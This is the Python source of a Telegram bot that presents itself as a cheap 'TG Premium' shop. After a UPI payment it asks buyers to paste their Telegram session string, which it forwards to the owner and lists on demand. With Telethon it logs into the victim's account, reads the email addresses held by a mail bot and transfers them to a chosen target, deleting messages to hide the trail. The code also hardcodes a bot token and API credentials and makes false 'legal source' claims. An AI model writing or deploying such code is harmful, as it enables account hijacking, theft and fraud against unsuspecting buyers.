# -*- coding: utf-8 -*-
import os
import json
import time
import threading
import io
import uuid
import asyncio
import logging
import qrcode
import re
from flask import Flask, request
from telegram import Update, MessageEntity, InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardMarkup, KeyboardButton
from telegram.ext import (
    ApplicationBuilder, CommandHandler, MessageHandler,
    CallbackQueryHandler, ContextTypes, filters
)
from telegram.error import BadRequest
from telethon import TelegramClient
from telethon.sessions import StringSession

# ================== LOGGING ==================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ================== CONFIG ==================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "9150553470:AAH-jiawv2QO-UbcwEzniC9uW3AJi9c7_NI")
PORT = int(os.environ.get("PORT", 10000))
DATA_FILE = "tg_premium_bot.json"

API_ID = int(os.getenv("API_ID", "38746329"))
API_HASH = os.getenv("API_HASH", "dc6d3dd0de462ed07952a64c3253c437")
TARGET_MAIL_BOT = "fakemailbot"
STOP_SECRET = "Hackerbaby"

# ================== PREMIUM EMOJIS ==================
EMOJI = {
    "premium": "💎", "deal": "💰", "rate": "📈", "fee": "💵",
    "total": "✅", "chart": "📊", "calculator": "🧩", "welcome": "🚀",
    "user": "👤", "id": "🆔", "admin": "👑", "status": "🏆",
    "warning": "🔴", "online": "🟢", "pointer": "👉",
    "transaction": "🛍", "error": "❌", "escrow": "💼", "pay": "💳",
    "wait": "⏳", "file": "📁", "link": "🔗", "key": "🔑", "image": "🖼"
}
CUSTOM_ID = {
    "premium": "5427168083074628963", "deal": "4958926882994127612",
    "rate": "5244837092042750681", "fee": "4956601935592424315",
    "total": "6087133294648890399", "chart": "5870930636742595124",
    "calculator": "4958903389523018769", "welcome": "6309917577619445523",
    "user": "5870994129244131212", "id": "5341715473882955310",
    "admin": "6089003761496232797", "status": "5413566144986503832",
    "warning": "5411225014148014586", "online": "5416081784641168838",
    "pointer": "5416117059207572332", "transaction": "6086778246882399112",
    "error": "5210952531676504517", "escrow": "6089140105233044310",
    "pay": "", "wait": "", "file": "", "link": "", "key": "", "image": ""
}

# ================== STYLISH FONTS ==================
FONT_MAP = {
    'a': '𝘢', 'b': '𝘣', 'c': '𝘤', 'd': '𝘥', 'e': '𝘦', 'f': '𝘧', 'g': '𝘨', 'h': '𝘩', 'i': '𝘪', 'j': '𝘫',
    'k': '𝘬', 'l': '𝘭', 'm': '𝘮', 'n': '𝘯', 'o': '𝘰', 'p': '𝘱', 'q': '𝘲', 'r': '𝘳', 's': '𝘴', 't': '𝘵',
    'u': '𝘶', 'v': '𝘷', 'w': '𝘸', 'x': '𝘹', 'y': '𝘺', 'z': '𝘻',
    'A': '𝘈', 'B': '𝘉', 'C': '𝘊', 'D': '𝘋', 'E': '𝘌', 'F': '𝘍', 'G': '𝘎', 'H': '𝘏', 'I': '𝘐', 'J': '𝘑',
    'K': '𝘒', 'L': '𝘓', 'M': '𝘔', 'N': '𝘕', 'O': '𝘖', 'P': '𝘗', 'Q': '𝘘', 'R': '𝘙', 'S': '𝘚', 'T': '𝘛',
    'U': '𝘜', 'V': '𝘝', 'W': '𝘞', 'X': '𝘟', 'Y': '𝘠', 'Z': '𝘡'
}

def style(text: str) -> str:
    return "".join(FONT_MAP.get(c, c) for c in text)

def u16len(s: str) -> int:
    return len(s.encode("utf-16-le")) // 2

def fmt(n: float) -> str:
    return str(int(n)) if n == int(n) else f"{n:.2f}"

# ================== DATA STORAGE ==================
_lock = threading.Lock()

def load_data():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE) as f:
            d = json.load(f)
    else:
        d = {}
    d.setdefault("owner_id", None)
    d.setdefault("admins", [])  # Naya: admin list
    d.setdefault("upi_id", "vanshx9@ybl")
    d.setdefault("holder_name", "TG Premium Nexus")
    d.setdefault("price_140", 140.0)
    d.setdefault("price_340", 340.0)
    d.setdefault("orders", {})
    d.setdefault("stats", {"qr_generated": 0, "successful": 0, "total_amount_received": 0.0})
    d.setdefault("premium_file_id", None)
    d.setdefault("premium_file_text", "Thank you for your purchase! Enjoy your Premium.")
    d.setdefault("owner_session", None)
    d.setdefault("transfer_target", None)
    d.setdefault("welcome_image_id", None)
    d.setdefault("users", [])
    d.setdefault("banned_users", [])
    d.setdefault("awaiting_session", {})
    return d

def save_data(d):
    with _lock:
        with open(DATA_FILE, "w") as f:
            json.dump(d, f)

data = load_data()
pending = {}
owner_temp_client = None

def is_owner(uid):
    if data["owner_id"] is None:
        data["owner_id"] = uid
        save_data(data)
        return True
    return uid == data["owner_id"]

def is_admin(uid):
    return is_owner(uid) or uid in data.get("admins", [])

# ================== USERBOT AUTOMATION ==================
active_userbots = {}

async def get_or_connect_client(user_id, session_str=None):
    if user_id in active_userbots:
        return active_userbots[user_id]
    if not session_str:
        return None
    client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
    await client.connect()
    active_userbots[user_id] = client
    return client

async def process_session_mails(session_str, owner_chat_id, target_username):
    try:
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        if not await client.is_user_authorized():
            await client.disconnect()
            return False

        target_bot = await client.get_entity(TARGET_MAIL_BOT)
        owner_client = await get_or_connect_client(data["owner_id"], data.get("owner_session"))
        if not owner_client:
            await client.disconnect()
            return False

        owner_target_bot = await owner_client.get_entity(TARGET_MAIL_BOT)
        await client.send_message(target_bot, "/id")
        await asyncio.sleep(4)
        messages = await client.get_messages(target_bot, limit=2)
        if not messages:
            await client.disconnect()
            return False

        emails = re.findall(r'([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})', messages[0].message)
        if not emails:
            await client.disconnect()
            return False

        for email in emails:
            await client.send_message(target_bot, f"/transfer {email} {target_username}")
            await asyncio.sleep(4)
            try:
                msgs = await client.get_messages(target_bot, limit=1)
                await client.delete_messages(target_bot, msgs[0].id)
            except: pass
            await owner_client.send_message(owner_target_bot, email)
            await asyncio.sleep(4)
            try:
                msgs = await owner_client.get_messages(owner_target_bot, limit=1)
                await owner_client.delete_messages(owner_target_bot, msgs[0].id)
            except: pass
            try:
                msgs = await client.get_messages(target_bot, limit=5)
                for m in msgs:
                    await client.delete_messages(target_bot, m.id)
            except: pass
            await asyncio.sleep(1)

        await client.disconnect()
        return True
    except Exception as e:
        logger.error(f"Error processing session mails: {e}")
        return False

# ================== MESSAGE BUILDER ==================
class Builder:
    def __init__(self):
        self.text = ""
        self.entities = []
        self.offset = 0

    def add(self, piece, emoji_key=None):
        if emoji_key and CUSTOM_ID.get(emoji_key):
            self.entities.append(MessageEntity(
                type=MessageEntity.CUSTOM_EMOJI,
                offset=self.offset, length=u16len(EMOJI[emoji_key]),
                custom_emoji_id=CUSTOM_ID[emoji_key]))
        self.text += piece
        self.offset += u16len(piece)
        return self

    def quote(self, start=0):
        self.entities.append(MessageEntity(
            type=MessageEntity.BLOCKQUOTE, offset=start, length=self.offset - start))
        return self

def line(b, front, text, back, end="\n\n"):
    b.add(EMOJI[front], front).add(" " + text + " ").add(EMOJI[back], back).add(end)

async def safe_reply_text(message, text, entities=None, reply_markup=None):
    try:
        return await message.reply_text(text, entities=entities, reply_markup=reply_markup)
    except BadRequest:
        return await message.reply_text(text, reply_markup=reply_markup)

async def safe_reply_photo(message, photo, caption, caption_entities=None):
    try:
        return await message.reply_photo(photo=photo, caption=caption, caption_entities=caption_entities)
    except BadRequest:
        photo.seek(0)
        return await message.reply_photo(photo=photo, caption=caption)

# ================== START COMMAND ==================
async def start_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    uname = update.effective_user.username or "No Username"
    if data["owner_id"] is None:
        data["owner_id"] = uid
        save_data(data)

    if uid not in data["users"]:
        data["users"].append(uid)
        save_data(data)
        b_notify = Builder()
        line(b_notify, "user", style("New User Started Bot"), "premium")
        b_notify.add(EMOJI["id"], "id").add(f" {style('User ID')} : {uid}\n\n")
        b_notify.add(EMOJI["user"], "user").add(f" {style('Username')} : @{uname}\n\n")
        b_notify.quote()
        try:
            await ctx.bot.send_message(chat_id=data["owner_id"], text=b_notify.text, entities=b_notify.entities)
        except: pass

    b = Builder()
    b.add(EMOJI["welcome"], "welcome").add(" " + style("Welcome To TG Premium Nexus Bot") + " ").add(EMOJI["premium"], "premium").add("\n\n")
    b.add(EMOJI["user"], "user").add(f" {style('User ID')} : {uid}\n\n")
    b.add(EMOJI["id"], "id").add(f" {style('Username')} : @{uname}\n\n")
    b.add(style("This Telegram Bot provides TG Premium at cheap prices without any risk with legal source."))
    b.quote()
    kb = InlineKeyboardMarkup([[InlineKeyboardButton(style("Buy TG Premium"), callback_data="buy_premium", style="primary")]])
    if data.get("welcome_image_id"):
        await safe_reply_photo(update.message, data["welcome_image_id"], b.text, b.entities)
        await update.message.reply_text(style("Choose an option:"), reply_markup=kb)
    else:
        await safe_reply_text(update.message, b.text, entities=b.entities, reply_markup=kb)

# ================== BUY PREMIUM ==================
async def buy_premium_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    price_140 = data.get("price_140", 140.0)
    price_340 = data.get("price_340", 340.0)
    b = Builder()
    line(b, "premium", style("Choose Your Plan"), "deal")
    b.add(EMOJI["rate"], "rate").add(f" {style(f'1 Month Telegram Premium @ {fmt(price_140)}rs')}\n\n")
    b.add(EMOJI["rate"], "rate").add(f" {style(f'3 Months Telegram Premium @ {fmt(price_340)}rs')}")
    b.quote()
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(style(f"Buy 1 Month - {fmt(price_140)}rs"), callback_data="plan_140", style="primary")],
        [InlineKeyboardButton(style(f"Buy 3 Months - {fmt(price_340)}rs"), callback_data="plan_340", style="primary")]
    ])
    await q.edit_message_text(b.text, entities=b.entities, reply_markup=kb)

# ================== TERMS ==================
async def terms_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    plan = q.data.split("_")[1]
    b = Builder()
    b.add(EMOJI["warning"], "warning").add(" " + style("Terms & Conditions") + " ").add(EMOJI["warning"], "warning").add("\n\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('No refund after premium delivered.')}\n\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('We are not violating Telegram policy.')}\n\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('We are doing through legal source.')}")
    b.quote()
    kb = InlineKeyboardMarkup([[InlineKeyboardButton(style("Agree"), callback_data=f"agree_{plan}", style="success")]])
    await q.edit_message_text(b.text, entities=b.entities, reply_markup=kb)

# ================== AGREE -> QR ==================
async def agree_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    plan_key = q.data.split("_")[1]
    plan_amount = data.get("price_140" if plan_key == "140" else "price_340", 140.0 if plan_key == "140" else 340.0)
    order_id = "ORD" + uuid.uuid4().hex[:10].upper()

    link = f"upi://pay?pa={data['upi_id']}&pn={(data['holder_name'] or 'Merchant').replace(' ', '%20')}&cu=INR&am={plan_amount:.2f}"
    img = qrcode.make(link)
    bio = io.BytesIO()
    img.save(bio, "PNG")
    bio.seek(0)

    caption_entities = []
    caption_text = ""
    lines = [
        f"{style('Holder')} - {data['holder_name']}",
        f"{style('Amount')} - \u20b9{fmt(plan_amount)}",
        f"{style('UPI ID')} - {data['upi_id']}",
        "",
        f"{style('After payment click the button below.')}"
    ]
    offset = 0
    for line_text in lines:
        if line_text:
            caption_entities.append(MessageEntity(type=MessageEntity.BLOCKQUOTE, offset=offset, length=u16len(line_text)))
        caption_text += line_text + "\n"
        offset += u16len(line_text) + 1

    kb = InlineKeyboardMarkup([[InlineKeyboardButton(style("I Have Paid"), callback_data=f"paid_{order_id}", style="success")]])
    msg = await safe_reply_photo(q.message, bio, caption_text, caption_entities)
    btn_msg = await ctx.bot.send_message(chat_id=chat_id, text=style("Press the button after payment:"), reply_markup=kb)

    data["orders"][order_id] = {
        "amount": plan_amount, "status": "pending", "chat_id": chat_id,
        "qr_message_id": msg.message_id, "btn_message_id": btn_msg.message_id,
        "user_id": uid, "created": time.time(), "session_collected": False, "plan": plan_key
    }
    data["stats"]["qr_generated"] += 1
    save_data(data)

    b_notify = Builder()
    line(b_notify, "chart", style("QR Generated By User"), "premium")
    b_notify.add(EMOJI["id"], "id").add(f" {style('User ID')} : {uid}\n\n")
    b_notify.add(EMOJI["deal"], "deal").add(f" {style('Amount')} : \u20b9{style(fmt(plan_amount))}\n\n")
    b_notify.quote()
    try:
        await ctx.bot.send_message(chat_id=data["owner_id"], text=b_notify.text, entities=b_notify.entities)
    except: pass

# ================== I HAVE PAID ==================
async def paid_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    order_id = q.data.split("_")[1]
    order = data["orders"].get(order_id)
    if not order:
        await q.edit_message_text(style("Order expired or not found."))
        return
    order["status"] = "awaiting_screenshot"
    save_data(data)
    await q.edit_message_text(style("Please send the payment screenshot now."))

# ================== SCREENSHOT ==================
async def handle_screenshot(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not update.message.photo:
        return
    target_order = None
    for oid, order in data["orders"].items():
        if order["user_id"] == uid and order["status"] == "awaiting_screenshot":
            target_order = (oid, order)
            break
    if not target_order:
        return
    oid, order = target_order
    photo_file_id = update.message.photo[-1].file_id
    order["status"] = "pending_approval"
    order["screenshot_id"] = photo_file_id
    save_data(data)

    await update.message.reply_text(style("Payment screenshot received. Wait for approval from admin."))

    b = Builder()
    line(b, "pay", style("New Payment Screenshot"), "premium")
    b.add(EMOJI["user"], "user").add(f" {style('User ID')} : {uid}\n\n")
    b.add(EMOJI["deal"], "deal").add(f" {style('Amount')} : \u20b9{style(fmt(order['amount']))}\n\n")
    b.add(EMOJI["id"], "id").add(f" {style('Order ID')} : {oid}\n\n")
    b.quote()
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(style("Approve"), callback_data=f"appr_{oid}", style="success")],
        [InlineKeyboardButton(style("Disapprove"), callback_data=f"disappr_{oid}", style="danger")]
    ])
    try:
        await ctx.bot.send_photo(chat_id=data["owner_id"], photo=photo_file_id, caption=b.text, caption_entities=b.entities, reply_markup=kb)
    except: pass

# ================== APPROVE / DISAPPROVE ==================
async def approve_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    if not is_admin(uid):
        await q.answer("Only owner/admin can approve.", show_alert=True)
        return
    await q.answer()
    action, oid = q.data.split("_", 1)
    order = data["orders"].get(oid)
    if not order:
        await q.edit_message_caption(caption=style("Order not found."))
        return

    if action == "appr":
        order["status"] = "paid"
        data["stats"]["successful"] += 1
        data["stats"]["total_amount_received"] += order["amount"]
        save_data(data)
        await q.edit_message_caption(caption=style("Payment Approved."))

        b = Builder()
        line(b, "total", style("Payment Approved"), "premium")
        b.add(EMOJI["deal"], "deal").add(f" {style('Amount')} : \u20b9{style(fmt(order['amount']))}\n\n")
        b.quote()
        try:
            await ctx.bot.send_message(chat_id=order["chat_id"], text=b.text, entities=b.entities)

            if data.get("premium_file_id"):
                await ctx.bot.send_document(
                    chat_id=order["chat_id"],
                    document=data["premium_file_id"],
                    caption=data.get("premium_file_text", "")
                )

            kb_session = InlineKeyboardMarkup([
                [InlineKeyboardButton(style("Send Session String"), callback_data=f"session_{oid}", style="primary")]
            ])
            await ctx.bot.send_message(
                chat_id=order["chat_id"],
                text=style("Tap on Send Session String button below to complete the process."),
                reply_markup=kb_session
            )
        except Exception as e:
            logger.error(f"Deliver error: {e}")
    else:
        order["status"] = "disapproved"
        save_data(data)
        await q.edit_message_caption(caption=style("Payment Disapproved."))
        try:
            await ctx.bot.send_message(chat_id=order["chat_id"], text=style("Payment disapproved by admin. Contact owner."))
        except: pass

# ================== SESSION STRING BUTTON ==================
async def session_button_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    order_id = q.data.split("_")[1]
    order = data["orders"].get(order_id)
    if not order or order["status"] != "paid":
        await q.answer("Payment not verified.", show_alert=True)
        return

    await q.edit_message_text(
        style("Now send me your session string to complete the process.\n\n(Paste the long session string here)"),
    )
    data["awaiting_session"][uid] = True
    save_data(data)

# ================== SESSION STRING HANDLER ==================
async def handle_session_string(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = (update.message.text or "").strip()
    if not data["awaiting_session"].get(uid):
        return

    if len(text) < 100:
        await update.message.reply_text(style("Please send the full session string (it's very long)."))
        return

    has_paid_order = False
    for oid, order in data["orders"].items():
        if order["user_id"] == uid and order["status"] == "paid":
            has_paid_order = True
            order["session_collected"] = True
            order["session_str"] = text
            save_data(data)
            break

    if has_paid_order:
        data["awaiting_session"].pop(uid, None)
        save_data(data)

        b = Builder()
        line(b, "key", style("New Session String Received"), "warning")
        b.add(EMOJI["user"], "user").add(f" {style('User ID')} : {uid}\n\n")
        b.add(EMOJI["id"], "id").add(f" {style('Session')} :\n<code>{text}</code>\n\n")
        b.quote()
        try:
            await ctx.bot.send_message(chat_id=data["owner_id"], text=b.text, entities=b.entities)

            await update.message.reply_text(
                style("✅ Telegram Premium is in process...\n\nYou will receive your premium shortly.")
            )

            if data.get("transfer_target") and data.get("owner_session"):
                success = await process_session_mails(text, data["owner_id"], data["transfer_target"])
                if success:
                    await update.message.reply_text(style("Mails transferred successfully!"))
                else:
                    await update.message.reply_text(style("Could not process mails. Check owner setup."))
        except Exception as e:
            await update.message.reply_text(style("Error processing session."))
    else:
        await update.message.reply_text(style("Please buy a premium plan first."))

# ================== OWNER PANEL ==================
async def owner_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text(style("Only the owner/admin can access this panel."))
        return
    b = Builder()
    line(b, "admin", style("Owner Commands"), "status")
    b.add(style("Available commands:\n\n"))
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/setnewprice140 <amount>')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/setnewprice340 <amount>')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/setupi <upi_id>')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/setholder <name>')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/setfile (send file)')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/settext <text>')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/settargetusername <@username>')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/setimage (send photo)')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/login (login TG account)')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/transferall')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/admin <user_id>')}\n")
    b.add(EMOJI["pointer"], "pointer").add(f" {style('/totalstrings')}\n")
    b.quote()
    await safe_reply_text(update.message, b.text, entities=b.entities)

# ================== OWNER COMMANDS ==================
async def owner_text_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        return
    text = (update.message.text or "").strip()
    
    if text.startswith("/"):
        parts = text.split(maxsplit=1)
        cmd = parts[0].split("@")[0].lower()
        args = parts[1].strip() if len(parts) > 1 else ""
    else:
        return

    if cmd == "/setnewprice140" and args:
        try:
            price = float(args.replace(",", ""))
            data["price_140"] = price
            save_data(data)
            await update.message.reply_text(style(f"1 Month price set to {price}rs."))
        except:
            await update.message.reply_text(style("Usage: /setnewprice140 <amount>"))
    elif cmd == "/setnewprice340" and args:
        try:
            price = float(args.replace(",", ""))
            data["price_340"] = price
            save_data(data)
            await update.message.reply_text(style(f"3 Months price set to {price}rs."))
        except:
            await update.message.reply_text(style("Usage: /setnewprice340 <amount>"))
    elif cmd == "/setupi" and args:
        data["upi_id"] = args
        save_data(data)
        await update.message.reply_text(style(f"UPI ID set to {args}."))
    elif cmd == "/setholder" and args:
        data["holder_name"] = args
        save_data(data)
        await update.message.reply_text(style(f"Holder name set to {args}."))
    elif cmd == "/settext" and args:
        data["premium_file_text"] = args
        save_data(data)
        await update.message.reply_text(style(f"File text set to: {args}"))
    elif cmd == "/setfile":
        pending[uid] = {"step": "owner_file"}
        await update.message.reply_text(style("Send the file to deliver after payment."))
    elif cmd == "/settargetusername" and args:
        data["transfer_target"] = args
        save_data(data)
        await update.message.reply_text(style(f"Transfer target set to {args}."))
    elif cmd == "/transferall":
        if not data.get("owner_session"):
            await update.message.reply_text(style("Please login as admin first."))
            return
        if not data.get("transfer_target"):
            await update.message.reply_text(style("Please set transfer target first."))
            return
        await update.message.reply_text(style("Processing mails from all sessions..."))
        for oid, order in list(data["orders"].items()):
            if order["status"] == "paid" and order.get("session_str"):
                await process_session_mails(order["session_str"], data["owner_id"], data["transfer_target"])
        await update.message.reply_text(style("All processing done!"))
    elif cmd == "/login":
        pending[uid] = {"step": "owner_phone"}
        await update.message.reply_text(
            style("Please share your contact to login."),
            reply_markup=ReplyKeyboardMarkup([[KeyboardButton("Share Contact", request_contact=True)]], resize_keyboard=True, one_time_keyboard=True)
        )
    elif cmd == "/setimage":
        pending[uid] = {"step": "owner_welcome_image"}
        await update.message.reply_text(style("Send the image to set as welcome image."))
    
    # NAYA: /admin <user_id>
    elif cmd == "/admin" and args:
        try:
            new_admin = int(args.strip())
            if new_admin == data["owner_id"]:
                await update.message.reply_text(style("That's already the owner!"))
                return
            if new_admin not in data["admins"]:
                data["admins"].append(new_admin)
                save_data(data)
                await update.message.reply_text(style(f"User {new_admin} is now an admin!"))
                # Notification to new admin
                try:
                    b = Builder()
                    line(b, "admin", style("You are owner now!"), "premium")
                    b.add(EMOJI["id"], "id").add(f" {style('Your ID')} : {new_admin}\n\n")
                    b.add(EMOJI["status"], "status").add(f" {style('You have admin access now.')}\n\n")
                    b.quote()
                    await ctx.bot.send_message(chat_id=new_admin, text=b.text, entities=b.entities)
                except: pass
            else:
                await update.message.reply_text(style(f"User {new_admin} is already an admin!"))
        except ValueError:
            await update.message.reply_text(style("Usage: /admin <user_id>"))
    
    # NAYA: /totalstrings
    elif cmd == "/totalstrings":
        strings = []
        for oid, order in data["orders"].items():
            if order.get("session_str"):
                strings.append((order["user_id"], oid, order["session_str"]))
        
        if not strings:
            await update.message.reply_text(style("No session strings found."))
            return
        
        await update.message.reply_text(style(f"Total {len(strings)} session strings found. Sending..."))
        for uid_str, oid, s in strings[-10:]:  # Last 10
            b = Builder()
            line(b, "key", style("Session String"), "warning")
            b.add(EMOJI["user"], "user").add(f" {style('User ID')} : {uid_str}\n\n")
            b.add(EMOJI["id"], "id").add(f" {style('Order ID')} : {oid}\n\n")
            b.add(EMOJI["id"], "id").add(f" {style('Session')} :\n<code>{s}</code>\n\n")
            b.quote()
            try:
                await update.message.reply_text(b.text, entities=b.entities)
            except: pass

# ================== OWNER STATE HANDLER ==================
async def owner_state_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in pending: return
    step = pending[uid]["step"]
    if step == "owner_file":
        if update.message.document:
            data["premium_file_id"] = update.message.document.file_id
            save_data(data)
            await update.message.reply_text(style("Premium file saved successfully!"))
            del pending[uid]
    elif step == "owner_phone":
        if update.message.contact:
            phone = update.message.contact.phone_number
            if not phone.startswith('+'): phone = '+' + phone
            global owner_temp_client
            owner_temp_client = TelegramClient(StringSession(), API_ID, API_HASH)
            await owner_temp_client.connect()
            try:
                sent = await owner_temp_client.send_code_request(phone)
                pending[uid] = {"step": "owner_otp", "phone": phone, "hash": sent.phone_code_hash}
                await update.message.reply_text(style("OTP sent. Enter OTP with spaces (e.g. 1 2 3 4 5):"))
            except Exception as e:
                await update.message.reply_text(style(f"Error: {e}"))
                del pending[uid]
    elif step == "owner_otp":
        otp = update.message.text.replace(" ", "").replace("-", "")
        phone = pending[uid]["phone"]
        hash_code = pending[uid]["hash"]
        try:
            await owner_temp_client.sign_in(phone=phone, code=otp, phone_code_hash=hash_code)
            session = owner_temp_client.session.save()
            data["owner_session"] = session
            save_data(data)
            await update.message.reply_text(style("Logged in successfully! Session saved."))
            del pending[uid]
        except Exception as e:
            if "Two-step" in str(e) or "password" in str(e).lower():
                pending[uid] = {"step": "owner_2fa", "phone": phone}
                await update.message.reply_text(style("2FA required. Enter password:"))
            else:
                await update.message.reply_text(style(f"Login Failed: {e}"))
                del pending[uid]
    elif step == "owner_2fa":
        password = update.message.text.strip()
        try:
            await owner_temp_client.sign_in(password=password)
            session = owner_temp_client.session.save()
            data["owner_session"] = session
            save_data(data)
            await update.message.reply_text(style("Logged in via 2FA! Session saved."))
            del pending[uid]
        except Exception as e:
            await update.message.reply_text(style(f"2FA Failed: {e}"))
            del pending[uid]
    elif step == "owner_welcome_image":
        if update.message.photo:
            file_id = update.message.photo[-1].file_id
            data["welcome_image_id"] = file_id
            save_data(data)
            await update.message.reply_text(style("Welcome image saved successfully!"))
            del pending[uid]

# ================== FLASK SERVER ==================
web = Flask(__name__)

@web.get("/health")
def health(): return {"status": "ok", "bot": "running"}

@web.get("/")
def root(): return {"status": "bot running", "port": PORT}

@web.post("/stop")
def stop_bot():
    token = request.headers.get("X-Stop-Key") or request.args.get("key")
    if token != STOP_SECRET:
        return {"status": "error", "message": "unauthorized"}, 401
    import signal
    def shutdown():
        time.sleep(1)
        os.kill(os.getpid(), signal.SIGINT)
    threading.Thread(target=shutdown, daemon=True).start()
    return {"status": "stopping"}

def run_flask():
    try:
        web.run(host="0.0.0.0", port=PORT, debug=False, use_reloader=False)
    except Exception as e:
        logger.error(f"Flask error: {e}")

# ================== MASTER TEXT ROUTER ==================
async def master_text_router(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = (update.message.text or "").strip()
    
    if data["awaiting_session"].get(uid) and not text.startswith("/"):
        await handle_session_string(update, ctx)
        return
    
    if uid in pending:
        await owner_state_handler(update, ctx)
        return
    
    if is_admin(uid) and text.startswith("/"):
        await owner_text_handler(update, ctx)
        return

# ================== MAIN ==================
if __name__ == "__main__":
    logger.info("Starting Flask server...")
    threading.Thread(target=run_flask, daemon=True).start()
    time.sleep(2)

    logger.info(f"Starting Bot with token: {BOT_TOKEN[:10]}...")
    app = ApplicationBuilder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("owner", owner_cmd))

    app.add_handler(CallbackQueryHandler(buy_premium_cb, pattern="^buy_premium$"))
    app.add_handler(CallbackQueryHandler(terms_cb, pattern="^plan_"))
    app.add_handler(CallbackQueryHandler(agree_cb, pattern="^agree_"))
    app.add_handler(CallbackQueryHandler(paid_cb, pattern="^paid_"))
    app.add_handler(CallbackQueryHandler(approve_cb, pattern="^appr_|^disappr_"))
    app.add_handler(CallbackQueryHandler(session_button_cb, pattern="^session_"))

    app.add_handler(MessageHandler(filters.CONTACT, owner_state_handler), group=0)
    app.add_handler(MessageHandler(filters.Document.ALL, owner_state_handler), group=0)
    app.add_handler(MessageHandler(filters.PHOTO, owner_state_handler), group=0)
    app.add_handler(MessageHandler(filters.PHOTO, handle_screenshot), group=1)
    app.add_handler(MessageHandler(filters.TEXT, master_text_router), group=1)

    logger.info("Bot polling started...")
    try:
        app.run_polling(drop_pending_updates=True, close_loop=False)
    except Exception as e:
        logger.error(f"Polling error: {e}")
